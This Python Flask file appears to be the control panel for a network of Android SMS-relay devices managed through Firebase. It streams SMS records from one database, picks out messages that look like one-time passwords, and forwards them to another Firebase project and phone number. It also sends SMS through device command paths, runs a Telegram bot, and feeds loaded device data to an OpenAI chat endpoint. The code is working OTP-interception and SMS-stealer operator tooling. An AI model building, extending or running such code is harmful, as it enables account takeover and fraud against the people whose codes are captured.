        sse_url += "&auth=" + _q(source_auth, safe="")

    tpb._log("[FB-OTP] stream start label=", stream_label, "url=", sse_url)

    seen_keys: set[str] = set()
    baseline_done = False

    def handle_record(key: str | None, value: object) -> None:
        _fb_forward_if_otp(
            key=key,
            value=value,
            body_keys=body_keys,
            stream_label=stream_label,
            forward_lock=forward_lock,
            forwarded_bodies=forwarded_bodies,
            dest_url=dest_url,
            dest_auth=dest_auth,
            dest_device_id=dest_device_id,
            dest_phone=dest_phone,
            resolved_push_method=resolved_push_method,
            sim_slot=sim_slot,
            sms_to_format=sms_to_format,
        )

    def apply_event(ev_name: str, payload: dict) -> None:
        nonlocal baseline_done
        path = str(payload.get("path") or "/")
        data = payload.get("data")
        if not baseline_done:
            if ev_name == "put" and path == "/":
                if isinstance(data, dict):
                    for k in data.keys():
                        seen_keys.add(str(k))
                baseline_done = True
                tpb._log("[FB-OTP] baseline captured label=", stream_label, "keys=", len(seen_keys))
                return
            baseline_done = True

        if ev_name not in ("put", "patch"):
            return
        if data is None:
            return
        if path == "/":
            if isinstance(data, dict):
                for k, v in data.items():
                    # Do not skip keys already in seen_keys: Firebase often sends a root-level
                    # patch/put that updates an existing message id in place; skipping those
                    # drops new OTP bodies. Duplicate SMS is still suppressed in handle_record
                    # via forwarded_bodies.
                    seen_keys.add(str(k))
                    handle_record(str(k), v)
            return
        parts = [p for p in path.split("/") if p]
        if not parts:
            return
        top = parts[0]
        if len(parts) == 1:
            seen_keys.add(top)
            handle_record(top, data)
        else:
            field = parts[-1]
            if str(field).lower() in body_key_lower and isinstance(data, str):
                seen_keys.add(top)
                handle_record(top, {field: data})

    backoff = 0.5
    try:
        while not stop.is_set():
            try:
                r = requests.get(
                    sse_url,
                    headers={"Accept": "text/event-stream"},
                    stream=True,
                    timeout=(30, None),
                )
            except Exception as e:
                err = f"connect: {type(e).__name__}: {e}"
                _fb_listen_error = err
                tpb._log("[FB-OTP] connect error label=", stream_label, err)
                if stop.wait(min(backoff, 10.0)):
                    break
                backoff = min(backoff * 2, 10.0)
                continue

            with _fb_listen_req_lock:
                _fb_listen_active_rs.append(r)
            try:
                if not r.ok:
                    _fb_listen_error = f"HTTP {r.status_code}"
                    tpb._log("[FB-OTP] HTTP label=", stream_label, r.status_code)
                    if stop.wait(min(backoff, 10.0)):
                        break
                    backoff = min(backoff * 2, 10.0)
                    continue
                _fb_listen_error = None
                backoff = 0.5
                ev_name: str | None = None
                data_buf: list[str] = []
                for raw in r.iter_lines(chunk_size=1, decode_unicode=True):
                    if stop.is_set():
                        break
                    line = (raw or "").rstrip("\r")
                    if line == "":
                        if ev_name and data_buf:
                            data_str = "\n".join(data_buf)
                            try:
                                payload = json.loads(data_str) if data_str else {}
                            except Exception:
                                payload = {}
                            try:
                                if ev_name in ("put", "patch") and isinstance(payload, dict):
                                    apply_event(ev_name, payload)
                                elif ev_name == "auth_revoked":
                                    _fb_listen_error = "auth_revoked"
                                    stop.set()
                            except Exception as e:
                                tpb._log("[FB-OTP] handler error:", type(e).__name__, str(e))
                        ev_name = None
                        data_buf = []
                        continue
                    if line.startswith(":"):
                        continue
                    if line.startswith("event:"):
                        ev_name = line[6:].strip()
                    elif line.startswith("data:"):
                        data_buf.append(line[5:].lstrip())
            finally:
                try:
                    r.close()
                except Exception:
                    pass
                with _fb_listen_req_lock:
                    try:
                        _fb_listen_active_rs.remove(r)
                    except ValueError:
                        pass

            if stop.is_set():
                break
            tpb._log("[FB-OTP] stream ended label=", stream_label, "; reconnecting…")
            if stop.wait(0.5):
                break
            baseline_done = False
            seen_keys.clear()
            time.sleep(0)
    except Exception as e:
        tpb._log("[FB-OTP] path thread error label=", stream_label, type(e).__name__, str(e))
    finally:
        tpb._log("[FB-OTP] path thread exit label=", stream_label)


def _fb_listen_worker(
    source_url: str,
    source_auth: str,
    source_sms_paths: list[str],
    body_keys: list[str],
    dest_url: str,
    dest_auth: str,
    dest_device_id: str,
    dest_phone: str,
    push_method: str,
    sim_slot: int,
    sms_to_format: str | None,
) -> None:
    """
    Subscribe to one or more Firebase RTDB subtrees via REST SSE (test3 uses both
    ``messages/{id}`` and ``user_sms/{id}``). Forward SMS that match OTP heuristics.
    """
    global _fb_listen_running, _fb_listen_error, _fb_listen_stop

    _fb_listen_error = None
    stop = _fb_listen_stop or threading.Event()
    _fb_listen_stop = stop

    base = (source_url or "").rstrip("/")
    paths = [p.strip().strip("/") for p in source_sms_paths if (p or "").strip()]
    if not paths:
        _fb_listen_error = "no source_sms_paths"
        _fb_listen_running = False
        return

    resolved_push_method = (push_method or "auto").strip().lower()
    if resolved_push_method == "auto":
        resolved_push_method = _infer_push_method_like_panel(dest_url, dest_auth or None)
    tpb._log(
        "[FB-OTP] listen coordinator paths=",
        paths,
        "body_keys=",
        body_keys,
        "dest_push_method=",
        resolved_push_method,
    )

    forward_lock = threading.Lock()
    forwarded_bodies: set[str] = set()
    child_threads: list[threading.Thread] = []

    _fb_listen_running = True
    try:
        for i, sub in enumerate(paths):
            label = sub if len(sub) < 120 else sub[:117] + "..."
            t = threading.Thread(
                target=_fb_listen_one_sse_path,
                kwargs={
                    "base": base,
                    "sub_path": sub,
                    "stream_label": label,
                    "source_auth": source_auth,
                    "body_keys": body_keys,
                    "dest_url": dest_url,
                    "dest_auth": dest_auth,
                    "dest_device_id": dest_device_id,
                    "dest_phone": dest_phone,
                    "resolved_push_method": resolved_push_method,
                    "sim_slot": sim_slot,
                    "sms_to_format": sms_to_format,
                    "stop": stop,
                    "forward_lock": forward_lock,
                    "forwarded_bodies": forwarded_bodies,
                },
                daemon=True,
                name=f"fb-otp-sse-{i}",
            )
            t.start()
            child_threads.append(t)

        poll_th = threading.Thread(
            target=_fb_poll_recent_sms_loop,
            kwargs={
                "base": base,
                "source_auth": source_auth,
                "paths": list(paths),
                "body_keys": body_keys,
                "dest_url": dest_url,
                "dest_auth": dest_auth,
                "dest_device_id": dest_device_id,
                "dest_phone": dest_phone,
                "resolved_push_method": resolved_push_method,
                "sim_slot": sim_slot,
                "sms_to_format": sms_to_format,
                "stop": stop,
                "forward_lock": forward_lock,
                "forwarded_bodies": forwarded_bodies,
            },
            daemon=True,
            name="fb-otp-poll",
        )
        poll_th.start()
        child_threads.append(poll_th)

        stop.wait()
    except Exception as e:
        _fb_listen_error = f"{type(e).__name__}: {e}"
        tpb._log("[FB-OTP COORDINATOR ERROR]", _fb_listen_error)
    finally:
        with _fb_listen_req_lock:
            for r in list(_fb_listen_active_rs):
                try:
                    r.close()
                except Exception:
                    pass
            _fb_listen_active_rs.clear()
        for t in child_threads:
            t.join(timeout=5)
        _fb_listen_running = False
        tpb._log("[FB-OTP] listen stopped")


@app.route("/api/firebase/send-sms", methods=["POST"])
def firebase_send_sms():
    """
    Push outbound SMS via Firebase: webhook (clients/.../sendSms), clients_merge (PATCH …/clients/{id}),
    user_data (Ultra Admin), or verify_device (PUT Verify_Device/{id} with Number, Body, Status).
    """
    data = request.get_json(force=True, silent=True) or {}
    method = (data.get("method") or "webhook").strip().lower()
    firebase_url = (data.get("firebase_url") or "").strip().rstrip("/")
    firebase_auth = (data.get("firebase_auth") or "").strip()
    device_id = (data.get("device_id") or "").strip()
    message = (data.get("message") or "").strip()
    to_raw = (data.get("to") or "").strip()

    if not firebase_url or not device_id or not message:
        return jsonify(ok=False, error="firebase_url, device_id, and message are required"), 400

    try:
        sim_slot = int(data.get("sim_slot", 0))
    except (TypeError, ValueError):
        sim_slot = 0

    if method == "user_data":
        if not to_raw:
            return jsonify(ok=False, error="to (phone number) is required for user_data"), 400
        raw_tgt = data.get("target_device_id")
        target_device_id = (
            str(raw_tgt).strip()
            if raw_tgt is not None and str(raw_tgt).strip()
            else None
        )
        ok = tpb.push_via_user_data_command(
            device_id,
            to_raw,
            message,
            firebase_url=firebase_url,
            firebase_auth=firebase_auth or None,
            sim_slot=sim_slot,
            target_device_id=target_device_id,
        )
        return jsonify(ok=ok) if ok else (jsonify(ok=False, error="Firebase PATCH failed or HTTP error"), 502)

    if method == "verify_device":
        if not to_raw:
            return jsonify(ok=False, error="to (phone number) is required for verify_device"), 400
        ok = tpb.push_via_verify_device(
            device_id,
            to_raw,
            message,
            firebase_url=firebase_url,
            firebase_auth=firebase_auth or None,
        )
        return jsonify(ok=ok) if ok else (jsonify(ok=False, error="Firebase PUT Verify_Device failed or HTTP error"), 502)

    if method == "clients_merge":
        if not to_raw:
            return jsonify(ok=False, error="to (recipient) is required for clients_merge"), 400
        extra = data.get("patch_extra") or data.get("extra_fields")
        if extra is not None and not isinstance(extra, dict):
            return jsonify(ok=False, error="patch_extra must be a JSON object if provided"), 400
        ok = tpb.push_via_clients_merge(
            to_raw,
            message,
            firebase_url=firebase_url,
            device_id=device_id,
            firebase_auth=firebase_auth or None,
            sim_slot=max(0, min(7, sim_slot)),
            sms_to_format=(str(data.get("sms_to_format")).strip() if data.get("sms_to_format") else None) or None,
            extra_fields=extra if isinstance(extra, dict) else None,
        )
        return jsonify(ok=ok) if ok else (jsonify(ok=False, error="Firebase PATCH clients/{id} failed or HTTP error"), 502)

    if method == "sendsms":
        if not to_raw:
            return jsonify(ok=False, error="to (recipient) is required for sendsms"), 400
        fmt_s = (str(data.get("sms_to_format")).strip() if data.get("sms_to_format") else None) or None
        sim_s = max(1, min(7, sim_slot or 1))
        ok = _push_via_sendsms(
            dest_url=firebase_url,
            dest_auth=firebase_auth or "",
            dest_device_id=device_id,
            dest_phone=to_raw,
            body=message,
            sim_slot=sim_s,
            sms_to_format=fmt_s,
        )
        return jsonify(ok=ok) if ok else (jsonify(ok=False, error="Firebase PUT sendsms/{id} failed or HTTP error"), 502)

    # webhook: same as telegram_push_bot.push_to_device
    if not to_raw:
        return jsonify(ok=False, error="to (recipient) is required"), 400
    ok = tpb.push_to_device(
        to_raw,
        message,
        firebase_url=firebase_url,
        device_id=device_id,
        firebase_auth=firebase_auth or None,
        sim_slot=max(0, min(7, sim_slot)),
        sms_to_format=(str(data.get("sms_to_format")).strip() if data.get("sms_to_format") else None) or None,
    )
    return jsonify(ok=ok) if ok else (jsonify(ok=False, error="Firebase PUT failed or HTTP error"), 502)


@app.route("/api/telegram/status")
def telegram_status():
    return jsonify(
        running=_telegram_running,
        error=_telegram_error,
    )


@app.route("/api/telegram/start", methods=["POST"])
def telegram_start():
    global _telegram_thread, _telegram_error, _telegram_config
    data = request.get_json(force=True, silent=True) or {}
    raw_ch = data.get("channel_id")
    try:
        if raw_ch is None or raw_ch == "":
            channel_id = int(tpb.TELEGRAM_CHANNEL_ID)
        else:
            channel_id = int(raw_ch)
    except (TypeError, ValueError):
        return jsonify(ok=False, error="Invalid channel_id"), 400

    firebase_url = (data.get("firebase_url") or "").strip().rstrip("/")
    device_id = (data.get("device_id") or "").strip()
    firebase_auth = (data.get("firebase_auth") or "").strip()
    try:
        sim_slot = int(data.get("sim_slot", 0))
    except (TypeError, ValueError):
        sim_slot = 0
    sim_slot = max(0, min(7, sim_slot))

    if not firebase_url or not device_id:
        return jsonify(ok=False, error="firebase_url and device_id are required"), 400

    raw_fmt = data.get("sms_to_format")
    sms_to_format = (str(raw_fmt).strip() if raw_fmt is not None and str(raw_fmt).strip() else None)

    raw_pm = data.get("push_method")
    if raw_pm is not None and str(raw_pm).strip():
        push_method = str(raw_pm).strip().lower()
    else:
        push_method = (os.environ.get("TELEGRAM_PUSH_METHOD") or "auto").strip().lower()

    if _telegram_running:
        _telegram_config.update({
            "firebase_url": firebase_url,
            "device_id": device_id,
            "firebase_auth": firebase_auth,
            "sim_slot": sim_slot,
            "sms_to_format": sms_to_format,
            "push_method": push_method,
            "channel_id": channel_id,
        })
        tpb._log("[TELEGRAM CONFIG UPDATE] updated active device to", device_id)
        return jsonify(ok=True, message="Config updated dynamically")

    _telegram_config = {
        "firebase_url": firebase_url,
        "device_id": device_id,
        "firebase_auth": firebase_auth,
        "sim_slot": sim_slot,
        "sms_to_format": sms_to_format,
        "push_method": push_method,
        "channel_id": channel_id,
    }

    _telegram_error = None
    _telegram_thread = threading.Thread(
        target=_telegram_worker,
        daemon=True,
        name="telegram-push",
    )
    _telegram_thread.start()
    return jsonify(ok=True)


@app.route("/api/telegram/stop", methods=["POST"])
def telegram_stop():
    client = _telegram_client_holder.get("client")
    loop = _telegram_loop
    if client and loop and loop.is_running():
        try:
            fut = asyncio.run_coroutine_threadsafe(client.disconnect(), loop)
            fut.result(timeout=15)
        except Exception:
            pass
    return jsonify(ok=True)


_DEFAULT_FB_OTP_BODY_KEYS = [
    "body",
    "msg",
    "content",
    "text",
    "message",
    "sms",
    "SMS",
    "messageText",
    "Body",
    "fullMessage",
    "full_message",
    "message_body",
    "smsBody",
    "displayMessage",
]


@app.route("/api/debug/log", methods=["POST"])
def debug_log():
    """Print structured panel-side debug records to the server terminal."""
    data = request.get_json(force=True, silent=True) or {}
    tag = str(data.get("tag") or "PANEL-DEBUG").strip() or "PANEL-DEBUG"
    fields = data.get("fields") if isinstance(data.get("fields"), (dict, list)) else data
    try:
        rendered = json.dumps(fields, ensure_ascii=False)
    except Exception:
        rendered = repr(fields)
    if len(rendered) > 4000:
        rendered = rendered[:4000] + "…(truncated)"
    tpb._log(f"[{tag}]", rendered)
    return jsonify(ok=True)


@app.route("/api/firebase-listen/status")
def firebase_listen_status():
    return jsonify(
        running=_fb_listen_running,
        error=_fb_listen_error,
        matched=int(_fb_listen_stats.get("matched", 0) or 0),
        forwarded=int(_fb_listen_stats.get("forwarded", 0) or 0),
        last_match_at=_fb_listen_stats.get("last_match_at"),
        last_body=_fb_listen_stats.get("last_body"),
    )


@app.route("/api/firebase-listen/start", methods=["POST"])
def firebase_listen_start():
    global _fb_listen_thread, _fb_listen_stop, _fb_listen_error
    if _fb_listen_running:
        return jsonify(ok=False, error="Firebase OTP listener already running"), 400

    data = request.get_json(force=True, silent=True) or {}
    source_url = (data.get("source_firebase_url") or "").strip().rstrip("/")
    source_auth = (data.get("source_firebase_auth") or "").strip()

    raw_paths = data.get("source_sms_paths")
    if isinstance(raw_paths, list) and raw_paths:
        source_sms_paths = [str(p).strip().strip("/") for p in raw_paths if str(p).strip()]
    else:
        single = (data.get("source_sms_path") or "").strip().strip("/")
        source_sms_paths = [single] if single else []

    raw_keys = data.get("body_keys")
    if isinstance(raw_keys, list) and raw_keys:
        body_keys = [str(k).strip() for k in raw_keys if str(k).strip()]
    else:
        body_keys = list(_DEFAULT_FB_OTP_BODY_KEYS)

    dest_url = (data.get("dest_firebase_url") or "").strip().rstrip("/")
    dest_auth = (data.get("dest_firebase_auth") or "").strip()
    dest_device_id = (data.get("dest_device_id") or "").strip()
    dest_phone = (data.get("dest_phone") or "").strip()

    raw_pm = data.get("push_method")
    push_method = str(raw_pm).strip().lower() if raw_pm is not None and str(raw_pm).strip() else "auto"

    try:
        sim_slot = int(data.get("sim_slot", 0))
    except (TypeError, ValueError):
        sim_slot = 0
    sim_slot = max(0, min(7, sim_slot))

    raw_fmt = data.get("sms_to_format")
    sms_to_format = str(raw_fmt).strip() if raw_fmt is not None and str(raw_fmt).strip() else None

    if not source_url:
        return jsonify(ok=False, error="source_firebase_url is required"), 400
    if not source_sms_paths:
        return jsonify(
            ok=False,
            error="source_sms_paths (or source_sms_path) is required — computed from the open device",
        ), 400
    if not dest_url or not dest_device_id or not dest_phone:
        return jsonify(ok=False, error="dest_firebase_url, dest_device_id and dest_phone are required"), 400

    _fb_listen_stats.update({
        "matched": 0,
        "forwarded": 0,
        "last_match_at": None,
        "last_body": None,
    })
    _fb_listen_error = None
    _fb_listen_stop = threading.Event()
    _fb_listen_thread = threading.Thread(
        target=_fb_listen_worker,
        args=(
            source_url,
            source_auth,
            source_sms_paths,
            body_keys,
            dest_url,
            dest_auth,
            dest_device_id,
            dest_phone,
            push_method,
            sim_slot,
            sms_to_format,
        ),
        daemon=True,
        name="firebase-otp-listen",
    )
    _fb_listen_thread.start()
    return jsonify(ok=True)


@app.route("/api/firebase-listen/stop", methods=["POST"])
def firebase_listen_stop():
    stop = _fb_listen_stop
    if stop is not None:
        stop.set()
    with _fb_listen_req_lock:
        for r in list(_fb_listen_active_rs):
            try:
                r.close()
            except Exception:
                pass
        _fb_listen_active_rs.clear()
    return jsonify(ok=True)


def _openai_configured() -> bool:
    return bool((os.environ.get("OPENAI_API_KEY") or "").strip())


def _openai_chat_messages(messages: list) -> tuple[dict | None, str | None]:
    """
    Call OpenAI Chat Completions. Returns (response_json, error_string).
    """
    import requests

    api_key = (os.environ.get("OPENAI_API_KEY") or "").strip()
    if not api_key:
        return None, "OPENAI_API_KEY not set on server"

    model = (os.environ.get("OPENAI_MODEL") or "gpt-4o-mini").strip() or "gpt-4o-mini"
    system = (os.environ.get("OPENAI_SYSTEM_PROMPT") or "").strip()
    payload_messages: list[dict[str, str]] = []
    has_client_system = any(
        isinstance(m, dict) and m.get("role") == "system" for m in messages
    )
    if system and not has_client_system:
        payload_messages.append({"role": "system", "content": system})
    for m in messages:
        role = m.get("role")
        content = m.get("content")
        if role not in ("user", "assistant", "system"):
            continue
        if not isinstance(content, str):
            content = "" if content is None else str(content)
        max_msg = int(os.environ.get("OPENAI_MAX_MESSAGE_CHARS", "350000"))
        if len(content) > max_msg:
            return None, "Message too long"
        payload_messages.append({"role": role, "content": content})

    if len(payload_messages) > 60:
        return None, "Too many messages"

    url = (os.environ.get("OPENAI_BASE_URL") or "https://api.openai.com/v1").rstrip("/") + "/chat/completions"
    try:
        r = requests.post(
            url,
            headers={
                "Authorization": f"Bearer {api_key}",
                "Content-Type": "application/json",
            },
            json={
                "model": model,
                "messages": payload_messages,
            },
            timeout=120,
        )
    except requests.RequestException as e:
        return None, str(e)

    try:
        data = r.json()
    except Exception:
        return None, f"OpenAI HTTP {r.status_code}: invalid JSON"

    if not r.ok:
        err = data.get("error") if isinstance(data, dict) else None
        if isinstance(err, dict):
            detail = err.get("message") or err.get("code") or str(err)
        else:
            detail = str(err) if err else r.text[:500]
        return None, f"OpenAI error ({r.status_code}): {detail}"

    choices = data.get("choices") if isinstance(data, dict) else None
    if not choices or not isinstance(choices, list):
        return None, "OpenAI: empty response"
    msg = choices[0].get("message") if isinstance(choices[0], dict) else None
    content = msg.get("content") if isinstance(msg, dict) else None
    if content is None:
        return None, "OpenAI: no assistant message"
    return {"role": "assistant", "content": str(content)}, None


@app.route("/api/ai/status")
def ai_status():
    return jsonify(
        configured=_openai_configured(),
        model=(os.environ.get("OPENAI_MODEL") or "gpt-4o-mini").strip() or "gpt-4o-mini",
    )


@app.route("/api/ai/chat", methods=["POST"])
def ai_chat():
    data = request.get_json(force=True, silent=True) or {}
    raw = data.get("messages")
    if not isinstance(raw, list) or len(raw) == 0:
        return jsonify(ok=False, error="Expected a non-empty JSON `messages` array"), 400

    cleaned: list[dict[str, str]] = []
    for item in raw:
        if not isinstance(item, dict):
            continue
        role = item.get("role")
        content = item.get("content")
        if role not in ("user", "assistant"):
            continue
        if not isinstance(content, str):
            return jsonify(ok=False, error="Each message needs string `content`"), 400
        cleaned.append({"role": role, "content": content})

    if not cleaned:
        return jsonify(ok=False, error="No valid messages"), 400

    if not _openai_configured():
        return jsonify(ok=False, error="OPENAI_API_KEY not configured on server"), 503

    fb_raw = data.get("firebase_context")
    fb_str = fb_raw.strip() if isinstance(fb_raw, str) else ""
    max_fb = int(os.environ.get("OPENAI_MAX_FIREBASE_CONTEXT_CHARS", "280000"))
    if len(fb_str) > max_fb:
        fb_str = (
            fb_str[:max_fb]
            + "\n\n[TRUNCATED by server: max "
            + str(max_fb)
            + " characters — reduce loaded data or raise OPENAI_MAX_FIREBASE_CONTEXT_CHARS]"
        )

    system_parts: list[str] = []
    extra = (os.environ.get("OPENAI_SYSTEM_PROMPT") or "").strip()
    if extra:
        system_parts.append(extra)
    system_parts.append(_FIREBASE_AI_SYSTEM)
    if fb_str:
        system_parts.append("--- FIREBASE SNAPSHOT ---\n" + fb_str)
    else:
        system_parts.append(
            "--- FIREBASE SNAPSHOT ---\n(empty — click “Load Firebase” in the panel so JSON is loaded, then ask again.)"
        )
    combined_system = "\n\n".join(system_parts)
    cleaned.insert(0, {"role": "system", "content": combined_system})

    msg, err = _openai_chat_messages(cleaned)
    if err:
        return jsonify(ok=False, error=err), 502
    return jsonify(ok=True, message=msg)


def main():
    # Match telegram_push_bot env loading
    tpb._load_dotenv()
    tpb._load_firebase_config()
    port = int(os.environ.get("PANEL_PORT", "8765"))
    host = os.environ.get("PANEL_HOST", "127.0.0.1")
    print(f"Panel: http://{host}:{port}/")
    app.run(host=host, port=port, debug=False, threaded=True)


if __name__ == "__main__":
    main()
